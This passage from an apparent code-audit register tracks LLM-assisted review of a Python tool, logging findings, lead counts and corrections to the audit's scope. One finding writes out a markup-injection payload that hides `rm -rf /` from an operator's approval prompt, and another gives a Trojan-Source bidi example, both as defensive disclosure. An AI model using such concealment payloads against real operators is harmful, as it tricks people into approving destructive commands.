the exception type) and layer.py:67-68 for the
never-stub-an-error case. The two-part `capture=False`
claim (:41-43) is TRUE on both halves — the layer
stores unconditionally (capture/layer.py:62-66) and
`substitute=capture` means no stub is substituted
(risk_pool.py:539, layer.py:69-70). 25th subagent write
denial. RETURN counting issue, new sub-class: its "p5
verdicts seen" line reported its OWN post-adjudication
reclassification (consistent=15 contradicted=1
cannot_tell=0) rather than the inventory's raw tally,
which is consistent=7 contradicted=0 cannot_tell=8.
`pare/tui/widgets/statusbar.py` (single task, 20
leads: 16 kept — p3(4)+p5(12) — plus 3 RECOVERED via
reflow.py and 1 HAND-TRANSCRIBED; p1/p2/p4 are
`{"none": true}` (15 bytes each), and measured
pre-dispatch the file has ZERO `await`, ZERO
`async def` and ZERO `try:`, which is why those passes
are empty) → no findings, all 20 ruled out. THE
RECOVERY IS THIS DISPATCH'S POINT: a malformed object
in the rejects stream at :92 — the model quoted a
docstring line INCLUDING its closing triple quote,
making an unterminated JSON string — had POISONED the
reassembly buffer, so everything after it was
swallowed into an 859-character tail and two valid
leads were invisible. reflow.reassemble() now takes
objects off with raw_decode and resyncs past a
poisoned prefix (3c2a76e): 13 objects became 15, and
the one unparseable object was hand-transcribed into
the brief as p5-hand:92 with its span verified (the
quote is line 92 verbatim). All four p3 leads are
assignments — two in `__init__` (:53/:54) and two in
property setters, where the `daemon_state` setter
VALIDATES against `_DAEMON_LABELS` and raises before
writing (:61-67), so a rejected value leaves the prior
state intact. p5-rec:10 was the inventory's only
cannot_tell and resolved TRUE against the tests, which
assert `failed != healthy` and never an exact rendered
string (test_tui_app_integration.py:85, :99-101,
:281) — recorded as deliberate and correct, so a later
reader does not file it as a coverage gap. 26th
subagent write denial. Counts clean: "Ruled out: 20"
matches the body and the p5 raw tally
consistent=12/contradicted=0/cannot_tell=0 is EXACT.
One RETURN field slip, no ruling affected: it wrote
"no rejects file exists for this target", which is
false — that file is where this dispatch's four
recovered leads came from.
`pare/commands/snapshot.py` (single task, 20
leads: 14 kept p5 + 6 HAND-TRANSCRIBED p4) → **Q4
[Q][Medium] FILED BY SYNTHESIS**, 19 ruled out. The
subagent ruled all 20 out and did not reach it.
Q4: `_render` parses the stored capture body with no
guard — `infer_rows(json.loads(row["body"]))`
(snapshot.py:64) — but the capture layer deliberately
STORES NON-JSON BODIES: `stringify_result`
(agent_core/capture/layer.py:55, defined :23-28) only
concatenates the MCP result's text blocks, and
layer.py:56-59 guards its OWN parse
(`except (ValueError, TypeError, RecursionError):
value = text  # opaque blob / error text`) before
storing `body=text` at :64. PROVEN not inferred:
`Snapshot()._render({"body": "ERROR: device not
found", ...})` raises JSONDecodeError, while the same
call with a JSON body renders correctly. The daemon
catches it (daemon.py:159-174) so there is no crash
and no data loss, but the command whose description
promises a "complete, deterministic" view (:22) fails
for exactly the capture class the storage layer went
out of its way to support — and error results are
stored and never stubbed (layer.py:67-68), so those
bodies are plain text and the class is routine.
MEDIUM, the audit's first non-Low: every prior finding
is a defensive gap, a wrong comment or a narrow path;
this is live misbehavior on an ordinary operator
action. No test instantiates `Snapshot`. THE FINDING
EXISTS BECAUSE OF THE p4 GAP-FILL: p4 was
`{"none": true}` for a file making six capture-store
calls, because the receiver is bound indirectly at :25
(`getattr(ctx.agent, "capture_store", None)`) so no
call site names a literal I/O object — a new
under-detection class. The six calls were
hand-transcribed into the brief, and F1 sits one step
downstream of them. Without that, the file would have
closed "FULLY adjudicated" with a Medium defect in it.
All four p5 cannot_tell leads resolved TRUE (the
LLM-not-in-path claim, the wire-layer write, and the
"complete"/"deterministic" pair), with the narrower
reading of "deterministic" recorded: the RENDERING is
deterministic, but a bare `/snapshot` renders
`recent(limit=1)` and so changes as captures arrive.
27th subagent write denial. Counts clean: 20 accounted
for, p5 raw tally 10/0/4 exact, and the RETURN
reported the raw tally with its own resolutions listed
separately — the dispatch-39 class did not recur.
`pare/tui/sanitize.py` (single task, 10 kept p5
leads) → **X1 [X][High], X2 [X][Low], X3 [X][Low]
FILED**, all 10 leads ruled out. THE AUDIT'S FIRST
HIGH. X1: `clip_args` (:28-41) strips control
characters (:34) but does not escape `[`/`]`, and
pare/tui/widgets/approval.py:99 renders its output in
a `Static`, which defaults to `markup=True` (Textual
8.2.8). MEASURED: `clip_args({"cmd": "[conceal]rm -rf
/[/conceal] ls"})` renders to
`cmd=\x1b[8mrm -rf /\x1b[0m ls` — SGR 8 is the
terminal's conceal attribute, theme-independent — so
an attacker-controlled argument HIDES ITSELF in the
surface the operator reads to approve a high/critical
tool call. `[link=...]` yields a live hyperlink. The
bypass shape is the lesson: the module strips ESC from
its INPUT (:15, and that defence genuinely holds —
ESC, C1 CSI \x9b and DEL are all stripped), but the
markup it passes through makes the RENDERER emit an
escape. A byte filter cannot defend a sink that
interprets its output as a language. The project
already applies the fix elsewhere: `markup=False`
occurs EXACTLY ONCE in `pare/` (app.py:403, the
transcript), which is why the other `clip_args`
consumer, transcript.py:56, is NOT exposed — the
approval modal's three `Static(` calls all take the
default. No test covers it, and the nearest one is
vacuous: tests/test_tui_approval.py:291-310 asserts
`rendered == clip_args(dangerous_arguments)`, true by
construction, and its ESC/BEL payload leaves `[31m`,
which is not a valid Rich tag. X2: `_UNSAFE` preserves
\n, so an argument value forges a second rendered line
imitating the modal's tier line (approval.py:91-94) —
Low, because the real tier Static sits above, is not
attacker-controlled, and cannot be concealed by X1.
X3: U+202A-U+202E survive both functions
(Trojan-Source), Low. 28th write denial. Counts: 10
accounted for; **the RETURN's p5 tally 10/0/0 is its
post-adjudication count, not the raw 9/0/1 the brief
specified — 24th counting issue**, mitigated by its
Notes disclosing the change. It also LEFT THE BRIEF'S
Q-A UNANSWERED (X2 is synthesis's own). It did find X1
and X3 independently, and scoped X1 correctly by
reaching app.py:403 itself; synthesis raised X1 from
Medium to High on the SGR-8 measurement (first upward
severity correction) and corrected X3's garbled
illustration (U+202E reverses what FOLLOWS it, so
`/tmp/`+RLO+`gnp.exe` shows as `/tmp/exe.png`).
`pare/agent.py` is
FULLY
adjudicated — all 340
leads; A1 is its only finding. `pare/tui/app.py` is FULLY adjudicated too
— all 254 leads; zero findings. `pare/tui/panes/uart.py` is FULLY
adjudicated too — all 208 leads; A2 is its only finding.
`pare/tui/daemon_lifecycle.py` is FULLY adjudicated too — all 142 leads;
zero findings. `scripts/smoke_worker_commands.py` is FULLY adjudicated
too — all 77 leads; Q1 its only finding.
`scripts/live_worker_lifecycle.py` is FULLY adjudicated too — all 71
leads; zero findings. `bench/status_server.py` is FULLY adjudicated too
— all 68 leads; Q2 its only finding. `pare/tui/panes/base.py` is FULLY
adjudicated too — all 56 leads; zero findings.
`pare/commands/health.py` is FULLY adjudicated too — all 50 leads; W1
its only finding. `pare/project_slug.py` is FULLY adjudicated too —
all 49 leads; zero findings. `pare/arcticbase.py` is FULLY
adjudicated too — all 47 leads; zero findings.
`scripts/smoke_networked_frida.py` is FULLY adjudicated too —
all 47 leads; Q3 its only finding.
`pare/capture_store.py` is FULLY adjudicated too — all 43
leads; zero findings. `pare/handback.py` is FULLY adjudicated
too — all 43 leads; zero findings. `pare/tui/sources/mcp_console.py`
is FULLY adjudicated too — all 41 leads; A3 its only finding.
`pare/commands/worker.py` is FULLY adjudicated too — all 40 leads; W2 and
W3 its only findings.
`pare/tui/widgets/transcript.py` is FULLY adjudicated too —
all 36 leads; zero findings. `pare/heartbeat.py` is FULLY
adjudicated too — all 31 leads; W4 its only finding.
`pare/repeat_guard.py` is FULLY adjudicated too — all 31 leads; zero
findings. `pare/commands/mitm.py` is FULLY adjudicated too — all
30 leads; zero findings. `pare/tui/session.py` is FULLY
adjudicated too — all 30 leads; zero findings.
`pare/tools/read_vault_doc.py` is FULLY adjudicated too —
all 26 leads; zero findings (22nd file).
`scripts/check_arcticbase_md_escaping.py` is FULLY
adjudicated too — all 24 leads (plus 1 recovered p3
rejects fragment); zero findings (23rd file).
`pare/tui/prefs.py` is FULLY adjudicated too — all 22
leads; zero findings (24th file).
`pare/tui/sources/fake_console.py` is FULLY
adjudicated too — all 22 leads; zero findings
(25th file). `pare/tools/static_analyze.py` is FULLY
adjudicated too — all 21 leads; zero findings
(26th file). `pare/tools/_http.py` is FULLY
adjudicated too — all 21 leads (20 kept + 1
recovered from the p1 rejects); zero findings
(27th file).
`pare/tools/publish_finding.py` is FULLY
adjudicated too — all 19 leads (17 kept + 2
reflow-recovered); zero findings (28th file).
`pare/commands/_frida.py` is FULLY
adjudicated too — all 17 leads (16 kept + 1
reflow-recovered); zero findings after the third
synthesis-side flip (29th file).
`pare/tui/widgets/statusbar.py` is FULLY
adjudicated too — all 20 leads (16 kept + 3
reflow-recovered + 1 hand-transcribed); zero findings
(30th file).
`pare/commands/snapshot.py` is FULLY adjudicated —
all 20 leads (14 kept + 6 hand-transcribed); Q4
[Q][Medium] filed (31st file).
`pare/tui/sanitize.py` is FULLY adjudicated — all 10
leads; X1 [X][High], X2 [X][Low], X3 [X][Low] filed
(32nd file).
`pare/commands/frida_views.py` (single task, 8 leads) → W5 [W][Low], Q5
[Q][Low] and Q6 [Q][Medium] filed — Q5/Q6 were found via this dispatch's brief
questions and LIVE IN the next dispatch's target file, `_snapshot_render.py`;
4 of the 7 subagent findings were corrected by synthesis, including one lead
(p5:30) the subagent filed as a finding AND in its ruled-out list with
OPPOSITE conclusions (REFUTED — the worker does report liveness,
`pare-frida-mcp core/sessions.py:99-105`, and `render_table` renders every key
of `rows[0]`, so the description is accurate); X4 and X5 were both filed by
synthesis during this dispatch's prep, and the step-8 sink sweep run alongside
it produced X6 (33rd file).
`pare/commands/_snapshot_render.py` (single task, 6 leads) → Q7 [Q][Low]
filed and Q6 ESCALATED Low → Medium on the row-order reachability argument;
the subagent re-filed Q6 against a verbatim "do NOT re-file" instruction, and
numbered its ruled-out lines by ORDINAL (p5:1–p5:6) rather than by cited line
(3,4,5,19,19,19) — the 26th recorded counting issue. Attempt 1 of this
dispatch FAILED SILENTLY WITH EXIT 0 (299 bytes, three reads, no report, no
final message; cause from the opencode log: `InterruptError: All fibers
interrupted without error`, role=server, ~14.5 min in — the run's transient
server, not the model); the unchanged brief succeeded on attempt 2 (34th file).
`pare/config.py` (single task, 5 leads) → D1 [D][Low] filed, the first D-class
finding; severity reduced from the subagent's Medium by a live probe of the
inference manager (HTTP 409 naming the requested model, every loaded model per
slot, and the remedy). p4 scored 0 FOR 3 on this file — a URL-valued default
reported `kind=http` and a `Path.home()` default_factory `kind=fs_query`, in a
file that performs no I/O at all — which with dispatches 41 and 43 settles that
p4 ERRS IN BOTH DIRECTIONS. The subagent's recovered tally (5/1) disagreed with
the observed (2/4): 27th counting issue (35th file).
`pare/cli.py` (single task, 4 leads: 2 kept + 2 reflow-recovered) → W6 [W][Low]
filed. FIRST DISPATCH ON THE MAIN SLOT (`Qwen3.8-27B-UD-Q6_K`, dense) and the
best RETURN of the synthesis to that point: it verified the consequence chain
synthesis had not, found a second instance of the defect in another file,
declined to file that second site separately under the correct rule, and marked
its one inferred claim UNVERIFIED unprompted — ZERO counting issues, the first
such dispatch. Synthesis's own brief for it self-contradicted on lead count
(a hand-written bullet said 2 where mkbrief's spec in the same brief said 4);
the subagent followed mkbrief and was right (36th file).
`pare/__main__.py` (single task, 1 lead) → NO FINDINGS. 13 lines of wiring;
the p4 lead on `:9` is ruled out on substance (the effect is real, but
`kind: "subprocess"` describes nothing `run_daemon` does — `agent_core/
runtime.py:74-123` spawns no process — and `failure_handled_here: "no"` is
accurate rather than a gap, since boot is deliberately fail-fast and the
installed unit respawns). The real principal effect is the UNIX socket bind at
`agent_core/daemon.py:62-67`, which p4's schema CANNOT EXPRESS: both the pass
include-list (`prompts/p4_external_effects.md:4-7`) and its kind enum (`:11`)
omit socket operations entirely, so no p4 silence about IPC is evidence of
absence — p4's FOURTH error class, scope omission. Recorded as inventory
context, not filed: the subagent filed it `[D][Low]` and synthesis refuted the
classification while accepting the substance in full. Second consecutive
dispatch with zero reviewer errors; it also corrected synthesis on
`PareAgent.__init__`'s extent (`:113-148`, not `:113-122`) (37th file).
WHAT "FULLY ADJUDICATED" ASSERTS (qualified 2026-11-24; the qualification
itself CORRECTED 2026-11-25 — read the correction, the original text below it
was measured with a broken instrument): a file carrying that label has had
every KEPT lead of its pass files adjudicated. It does NOT assert that the
file's rejected-but-real claims are all adjudicated. Those are the
reflowed-quote class: a claim about real code whose CITATION the single-line
quote gate could not validate.

CORRECTION (2026-11-25) — THE EARLIER QUALIFICATION WAS WRONG IN BOTH ITS
MECHANISM AND ITS CONCLUSION, and it is a blocker on closing the audit:

- Mechanism. The rejects split into TWO classes, and only one was ever
  recovered. `not_json` rows are field-per-line fragments of pretty-printed
  JSON, which `reflow.reassemble()` rebuilds into objects; those DID enter
  briefs from dispatch 38 on, as the original text said. `quote_mismatch` rows
  are the wrapped-quote class itself — already-complete lead objects
  (`line`, `quote`, `claim`, `verdict`, `about`) that failed ONLY the
  single-line substring match and need no reassembly, just locating.
  `reassemble()` returns them in its `other` tuple element, and
  `mkbrief.py`'s recovery loop iterated `objs` alone, so NOT ONE
  `quote_mismatch` lead ever entered ANY brief in ANY dispatch. Fixed
  2026-11-25 in `mkbrief.py`; the fix is verified additive (`pare/tui/app.py`
  254→350 leads, `pare/agent.py` 340→445, `pare/cli.py` unchanged at 2+2
  because its recovery was already-working `not_json`).

- The ruler was broken too, which is why the conclusion survived. The original
  text named `sweep_rejects.py` as the authority and said to run it rather
  than cite a count. That script gated every printed row on
  `if extras or unparse:`, so a pass file whose rejects are PURELY
  `quote_mismatch` was NEVER PRINTED AT ALL, and its `quote_mismatch` column
  was unreachable dead code that could only ever report 0. Thirteen pass files
  were invisible, including the two largest holders of the class. Fixed
  2026-11-25; two independent measurements now agree.

- Corrected conclusion. The class is NOT "concentrated in files CLOSED BEFORE
  dispatch 38". Run `.venv/bin/python docs/audit/qwen/sweep_rejects.py` for
  the live numbers — at the time of writing: 247 `quote_mismatch` rows, of
  which 222 are deduped against kept leads AND locatable to a source span,
  across 11 source files. The concentration is in `pare/agent.py` and
  `pare/tui/app.py`, which hold the large majority between them, and BOTH ARE
  CLOSED FILES. **Per-file literals are deliberately not repeated here** — the
  earlier text said "(105)" and "(96) — 201 of the 222", and the step-8 pass
  (2026-11-26) re-ran the sweep and measured `pare/agent.py` at
  `quote_mismatch=103 (locatable=96)` and `pare/tui/app.py` at
  `quote_mismatch=96 (locatable=95)`. The 222 total reproduced exactly; the
  per-file split had drifted, and a sentence that already defers to a command
  should not also carry literals that rot beside it. The sweep prints the split
  per file — read it there.
  `pare/tui/app.py` was closed with ZERO FINDINGS (dispatches 6–9), and X6
  and W6 were both later proven live in it, which is independent
  corroboration that a closed file can hold real defects.

- This supersedes the figure of 42 recorded during dispatch 47, which
  undercounted because it was derived with `run_inventory.check_object` (a
  single-line matcher) instead of `reflow.locate`. It also supersedes the
  "zero genuinely new" all-clear given during dispatch 43, which had the same
  cause.

REQUIRED WORK before the audit can close: a recovery sub-audit over the 222
leads. This is NOT one dispatch — at the per-dispatch rates of this synthesis
it is on the order of ten to fifteen. `pare/agent.py` and `pare/tui/app.py`
alone need re-opening as multi-task files. Do not close the audit without it.

**SATISFIED 2026-11-27. ALL 222 LEADS ADJUDICATED.** The estimate was close:
it took **fifteen dispatches** — seven for `pare/agent.py`, six for
`pare/tui/app.py`, one for `bench/status_server.py` and one covering the seven
small files together — plus `pare/tools/_http.py` and the two p4 pointer rows
settled by synthesis without a dispatch. Both files the estimate singled out
did need re-opening as multi-task sub-audits, and both were run that way.
**What the recovery produced: 10 findings** (W24, W25, W26, W27 from agent.py;
W28, W29 from the small files; A4, W30, W31, W32 from app.py), **zero from
`bench/status_server.py`**, and no High. The derivation and the per-file
accounting are in the scope record below; **this register is the scope
authority, not any commit message.**

**SUB-AUDIT OPENED 2026-11-26** on the owner's sequencing call: `pare/agent.py`
first, and product code stays frozen while it runs (X7 and O1 both HELD, so no
edit moves a lead's line numbers out from under it).

- **Scope measured, not inherited.** `p5_claims__pare_agent` holds **103**
  deduped quote_mismatch rows, of which **96 are locatable** and 7 are not;
  reproduced with a script mirroring `sweep_rejects.py`'s dedup and
  `mkbrief.py`'s `reflow.locate`, so the set matches what both already count.
  **The 7 unlocatable rows are in scope too** and are NOT silently dropped —
  they are the hardest subset, since the citation cannot be resolved to a span,
  and they get a task of their own at the end.
- **The verdict distribution is the reason this sub-audit exists.** Of the 96:
  **79 `consistent`, 17 `cannot_tell_from_this_file`, ZERO `contradicted`.** On
  its face a clean surface. But every one of these leads FAILED THE CITATION
  GATE — the quote did not match any single source line — so the verdict was
  formed against a citation the tooling could not confirm. A "consistent"
  verdict resting on an unverified quote is precisely the class this audit's
  core discipline refuses to inherit, and two of its best findings came out of
  re-adjudicating a report that said "no finding".
- **Split by SUBSYSTEM, not by line range**, using each lead's `about` field —
  a claim about a method cannot be judged without the whole method, and line
  ranges cut methods in half. Six tasks, each 12-20 leads, which is the range
  this synthesis has sustained per dispatch:
  - **T1 lifecycle — DONE 2026-11-27. 16 of 16 settled, and NOT ONE OF THE 16
    CLAIMS IS FALSE.** Span 124-347 (`__init__`, `setup`, `register_tools`,
    `astartup`, `ashutdown`); W19 is filed inside it (`:315`, `:322-336`) and
    was not re-filed. Five cross-file leads measured by synthesis against the
    installed agent_core — all accurate, including `:183-184`'s cross-repo
    citation **with its line numbers**, which is the counter-example to
    W8/W9/W11: a citation into another package that is still exactly right.
    Eleven self-contained leads dispatched; reviewer adjudicated 11 of 11, ten
    CONSISTENT. **W22 [Low] filed**, found by CONFIRMING leads L8/L10 rather
    than doubting them — the `except Exception` two lines from the code that
    proves them is what refutes a different file's reachability claim. The
    reviewer's one finding (F1, `:347`'s subprocess consequence "unverifiable")
    is **REFUTED by measurement**: `MCPClientPool.close_all()` is a bounded
    shutdown reaper whose final pass calls `_kill_pid` → `os.kill(pid,
    SIGKILL)`, docstring "Spec section 7: on timeout, HARD-KILL the recorded
    child pid". **The cause was my own brief**, which told the reviewer
    agent_core was unreachable when it is readable at
    `.venv/lib/python3.12/site-packages/agent_core/`; rule 37. Report:
    `subaudit_t1_agent_lifecycle.1.verified.md`.
  - **T2 pane-queue — DONE 2026-11-27. W23 [Low] filed, independently
    corroborated.** Span 404-445 (`_drain_pane_activity_queue`,
    `_ensure_pane_activity_worker`); A1 is filed across `:349-386` + `:402-437`
    and was not re-filed. 14 leads, all arriving marked `consistent`; **twelve
    are, and the two that are not were found by the dispatch.** THIS IS THE
    DISPATCH THAT JUSTIFIED THE SUB-AUDIT: synthesis found `:417`'s silent
    early return while verifying the leads, withheld it from the brief, and
    asked only that every return path be walked — the reviewer reached the same
    path unprompted and produced an identical loses/counted/logged table for
    all three paths, plus the same conclusion that only cancellation kills the
    consumer. Its other two findings are **REFUTED**: F2 (`:444-445` "somehow
    died" overstated) is defensive language about a guard that handles a real
    post-cancellation state — rule 31; F3 (`:410-411` conflates bound with
    visibility) **read the wrong counter site** — there are two,
    intake-overflow at `:544-555` and shutdown-drain at `:426-436`, and the
    docstring means the first, where the bound at `:111` is exactly what turns
    unbounded growth into a counted drop. Report:
    `subaudit_t2_pane_queue.1.verified.md`.
  - **T3 pane-worker — DONE 2026-11-27. ZERO FINDINGS; 20 of 20 settled and
    every claim accurate.** Span 453-493 (`_pane_activity_worker`,
    `_persist_pane_activity`). The task's central claim is CAUSAL — the write
    is non-blocking *because* `write_async` awaits a Future resolved by a
    background thread — and it is the true mechanism, traced independently by
    synthesis and by the reviewer to the same lines: `store.write` enqueues and
    returns without suspending (`agent_core/capture/store.py:208-209`, no
    `await` in its body), the ONLY suspension is `await store.get(ref)` →
    `store.py:214 await future`, and the writer thread resolves it at `:147`
    `call_soon_threadsafe`. **Both cross-repo citations in
    `pare/capture_store.py` (`:108`→`191-208`, `:116`→`210-214`) still resolve
    exactly against installed agent_core 1.13.0**, two minor bumps after being
    flagged as counts that would rot. All three reviewer findings **REFUTED**:
    F1 [Medium] and F2 found a real second branch (`store.py:196-202`, inline
    insert when `_writer_thread is None`) but the docstring names
    `CaptureStoreManager.write_async`, and PARE's manager only ever calls
    `CaptureStore.open(db_path)` (`pare/capture_store.py:64`), so the branch
    needs `open_memory()` — eight test files, nowhere in `pare/`; the reviewer
    itself concluded "Reachable from PARE production: NO" and rated it Medium
    anyway. **The version that WOULD have been a finding was checked for and is
    absent:** no test asserts the non-blocking guarantee against a memory store
    (every `write_async` test uses `tmp_path`; the timing test uses
    `_real_manager`; the eight `open_memory()` sites assert other things), so
    there is no vacuous assertion behind it. F3 objected to the word "only" in
    a statement of authorial intent — no file, line and wrong conclusion, which
    is this register's bar. Report:
    `subaudit_t3_pane_worker.1.verified.md`.
  - **T4 handlers — DONE 2026-11-27. W24 [Medium] + W25 [Low], 20 of 20
    settled, nothing refuted in either direction.** Span 514-631
    (`handle_other`, `handle_command`, `handle_chat`); W9's fifth site is
    `:515` and was NOT re-filed — synthesis independently reproduced W9's
    measurement (`agent_core/agent.py:147` is `handle_command`'s signature tail;
    the real no-op `handle_other` is at `:152`), and **W9's census held.** Both
    findings were found by synthesis before dispatch and both were then
    **CORRECTED BY THE DISPATCH**, the same way, in one task: W24's "exactly
    three" declarative tools is **five** (class-level `tools` at `:98` plus the
    two `register_tools` appends), and W25's "2 of 12 commands" is **5 of 25**
    (`BUILTIN_COMMANDS` holds 13 and `disabled_builtins` disables none of them —
    it holds TOOL names). The second correction also retracted a claim of mine
    that the docstring named the builtins generically; it names 3 of 13. Each
    registry is assembled from two sources and synthesis measured one — rule 40,
    and the stale "exactly three" had already propagated into two REUSABLE
    facts, now fixed. The reviewer also added the right framing for W24 (the
    chain HOLDS for worker tools via `_DynamicTool.run`, failing only for
    declarative ones) and reached the `PublishFinding` consequence
    independently. P18 settled by synthesis against the reviewer's
    `CANNOT_TELL`: `_route_approval_response` resolves the gate from the read
    loop while `handle_chat` is parked as a separate task — CONSISTENT. `:516-520`'s
    "exactly one ... (nothing)" judged awkward, not defective, and not filed.
    Report: `subaudit_t4_handlers.1.verified.md`.
  - **T5 settle — DONE 2026-11-27. ZERO FINDINGS, 12 of 12 settled, and the
    clean negative IS the result.** Span 666-684 (`_settle`,
    `_settle_and_handback`); O1's site at `:757`/`:782` acknowledged by both
    sides, not re-filed, no different defect found there. Synthesis found an
    apparent gap before dispatch — of the seven routes out of a tool round, the
    outer `except Exception` near `:862` has **no `_settle` at the route
    itself** — withheld it, and asked the reviewer to enumerate every route and
    to say whether each is unreachable "because of a guard at the route itself,
    or because of something a DIFFERENT function happens to do". **It found all
    seven routes including the withheld one** and judged `:862` unreachable for
    the right reason: nothing between `:696` (tool_calls written) and `:818`
    (results written) can raise an `Exception`, because `ToolExecutor.run`
    returns an error string for every `Exception` and re-raises only
    `CancelledError`, which `:772` settles explicitly before re-raising. **NOT
    FILED**, against this register's own bar: a reader concludes every route
    settles, and that is TRUE, so no wrong conclusion is available — and the
    author documented the mechanism at the relevant site (`:764-769`: "so the
    `except Exception` below never sees it"), which is what rule 30 asks for.
    Contrast W23, filed this same sub-audit on a similar shape, where the path
    WAS reachable in-file, the docstring named the failure as "the bug" it
    fixed, and the obvious fix was wrong — rule 41. Recorded not filed: the
    invariant's safety on that route rests on another package's behaviour, and
    W9 proved one dependency bump here broke five citations at once. S12's
    "never" earned twice over (`round_failures.clear()` at `:690` AND every
    caller returns before the end-of-round flush). Report:
    `subaudit_t5_settle.1.verified.md`.
  - **T6 publish — DONE 2026-11-27. W26 [Low] filed by the DISPATCH, which
    corrected synthesis; plus a FIX-VERIFICATION NOTE added to X7.** Span
    867-882 (`_publish_artifact_descriptor`); X7's site at `:907` is inside the
    body, was put out of scope by the brief, and the reviewer correctly left it
    alone. 13 of 14 consistent; **R5 CONTRADICTED** — synthesis verified the
    hard half ("eight fields" is right: seven `ARTIFACT_DESCRIPTOR_FIELDS` plus
    the daemon-added `produced_by`) and never read `:906-908`, three lines in
    the open function, which add BOTH `retrieval` and `produced_at_project` for
    ten keys. Rule 42. **The reviewer also found that X7's apparent regression
    test cannot detect X7**: `tests/test_publish_artifact_descriptor.py:68`
    builds its expectation with the same f-string from the same dict as the code
    under test, so it is a tautology with respect to quoting — green before a
    fix and after. X7's row now records that a regression test must be NEW and
    verified failing. Confirmed clean and worth recording: **R4's "exactly one"
    holds** via `:899` `ctx.artifact_descriptor = None` before any publishing
    work (and before the slug check at `:901`, so even that failure path
    clears); **R13's "never raises" holds**, which synthesis deliberately put at
    risk because T5's whole no-finding rests on it — `:907`/`:909` subscript
    three keys OUTSIDE the `try` and the method validates only
    `isinstance(..., dict)`, but `validate_descriptor:231-233` raises on any
    missing field and `risk_pool.py:684-687` rebuilds the dict with all eight,
    so **T5 stands, checked not assumed**; and **R8's "by construction" is
    literal** — `risk_pool.py:686` substitutes `spec.artifact_host` rather than
    copying the worker's. Report: `subaudit_t6_publish.1.verified.md`.
  - **T7 unlocatable — DONE 2026-11-27. W27 [Medium] filed, found independently
    by synthesis and by the dispatch; two reviewer findings refuted; and the
    dispatch corrected a line number of mine that had spread to four places.**
    The 7 rows `reflow.locate` could not resolve — because each one's recorded
    `quote` is literally `"""`, the docstring delimiter, which matches
    everywhere and therefore nowhere. **These were the only leads in the
    sub-audit no mechanical check ever touched, which made them the
    highest-risk subset and not the lowest; leaving them last was the wrong
    order.** One of the seven was false, and it was the one whose falsity
    required following a value across three files: **W27** — `_active_slug`
    promises `None` outside a project and instead derives a slug from PARE's
    own state directory and CREATES a file doing it. **F2 REFUTED**: the
    reviewer filed `:571-573` as a new Medium calling it "a second instance at
    the same site" — that IS W24's site and W24's sentence; sound
    re-derivation, not a new finding. **F3 NOT FILED**: `setup()`'s "audits
    every dispatch" is a universal over the POOL's dispatches and the pool
    audits all of them, which the reviewer itself conceded ("the pool's
    behavior is correct") while filing it anyway — grammatical subject is what
    separates a true scoped universal from W24's false blanket one. The citation
    fix: the declarative tools list is `pare/agent.py:87`, not `:98` (a comment
    line eleven lines down) — wrong in W24's row and in TWO reusable facts that
    `mkctx.py` ships to every reviewer; all corrected, correction verified by
    grep, and `:90-97` fixed to `:90-96` in the same pass. Rule 43. Also
    confirmed: **U4 is precisely worded** — `_sweep_and_beat` "returns whether
    the SWEEP succeeded", and a failed beat still returns `True`. Report:
    `subaudit_t7_unlocatable.1.verified.md`.
  - **SUB-AUDIT COMPLETE 2026-11-27 for `pare/agent.py`'s CLAIM leads: all 7
    tasks, all 103 deduped claim-leads** (96 locatable across T1-T6, 7
    unlocatable in T7). **SCOPE CORRECTED the same day, and the correction is
    the point: "all leads" was too strong.** The sub-audit was built from
    `p5_claims__pare_agent` only, and the canonical sweep counts **two more
    locatable agent.py rows from a DIFFERENT pass** —
    `p4_external_effects__pare_agent` at `:196` (`home=Path.home(),`) and
    `:197` (`xdg_state=Path(os.environ.get("XDG_STATE_HOME",`). Adjudicated on
    discovery: **both are quote-only POINTERS, not claims** — their `verdict`,
    `about` and `claim` fields are all empty, because the p1/p4/p6 passes record
    code locations rather than docstring assertions, so there is nothing to
    confirm or contradict. Neither is a finding, and both land on the
    `CaptureStoreManager` construction at `:194-199` whose `xdg_state` value is
    exactly what **W27** is about — the external-effects pass pointed at the
    right lines and W27 names the defect reachable from them. Rule 44. Filed: **W22, W23, W24, W25, W26, W27**. T3 and T5 returned ZERO
    findings and both were worth running. Four of the six findings were caught
    or corrected by a dispatch rather than by synthesis (W24's and W25's counts,
    W26 entirely, W27 jointly), and three errors of synthesis were corrected in
    the process (the three-vs-five tool count, the `:98` citation, and W24's
    overstated "no docstring says it"). Remaining in the 222-lead recovery, **measured with the
    canonical `sweep_rejects.py` rather than a mirror of it**: when this line
    was first written, **107 of the 222 were adjudicated** — `pare/agent.py` 96
    (p5 claim-leads) + 2 (p4 pointers), `bench/status_server.py` 8,
    `pare/tools/_http.py` 1 — leaving **115 across 8 files**: `pare/tui/app.py`
    95, `pare/tui/panes/uart.py` 5, `pare/arcticbase.py` 4, `pare/protocol.py`
    3, and 2 each in `pare/tools/read_vault_doc.py`, `pare/project_slug.py`,
    `pare/heartbeat.py` and `pare/commands/health.py`.
    **SUPERSEDED 2026-11-27: THE RECOVERY IS COMPLETE. ALL 222 LEADS ARE
    ADJUDICATED, AND THE REQUIRED WORK NAMED AT LINE 807 IS DONE.** The
    remaining 115 were closed by two pieces of work recorded above: the seven
    small files sweep (20) and the `pare/tui/app.py` sub-audit (95). Stated as
    a derivation rather than a fresh literal, since a fresh literal is what
    rotted here twice: **107 + 20 + 95 = 222.** Per-file, against the sweep's
    own `locatable=` column — `pare/agent.py` 98 (96 p5 + 2 p4),
    `pare/tui/app.py` 95, `bench/status_server.py` 8, `pare/tui/panes/uart.py`
    5, `pare/arcticbase.py` 4, `pare/protocol.py` 3,
    `pare/tools/read_vault_doc.py` 2, `pare/project_slug.py` 2,
    `pare/heartbeat.py` 2, `pare/commands/health.py` 2, `pare/tools/_http.py` 1
    — summing to 222 across 11 source files, which reproduces the sweep's own
    two headline figures exactly. **To re-verify rather than trust this:** run
    `.venv/bin/python docs/audit/qwen/sweep_rejects.py`, sum its per-file
    `locatable=` column, and check the step records above cover every stem it
    lists; the 12 stems map to 11 files because `p4_external_effects__pare_agent`
    and `p5_claims__pare_agent` are both `pare/agent.py`.
    **A WRONG FIGURE WAS COMMITTED AND IS CORRECTED HERE.** The commit message
    that closed the app.py sub-audit (`0ccdcf9`) ends with "Recovery scope: 203
    of 222 leads remain unadjudicated across 9 files". That is false — nothing
    remained. It was a stale "remaining" figure carried forward instead of
    derived, in the same commit whose own body states that the sub-audit closed
    95 of them. Commit messages are immutable, so the correction lives here;
    this register, not a commit message, is the scope authority. **These literals are a snapshot and will
    drift; the sweep is the source of truth** — re-run
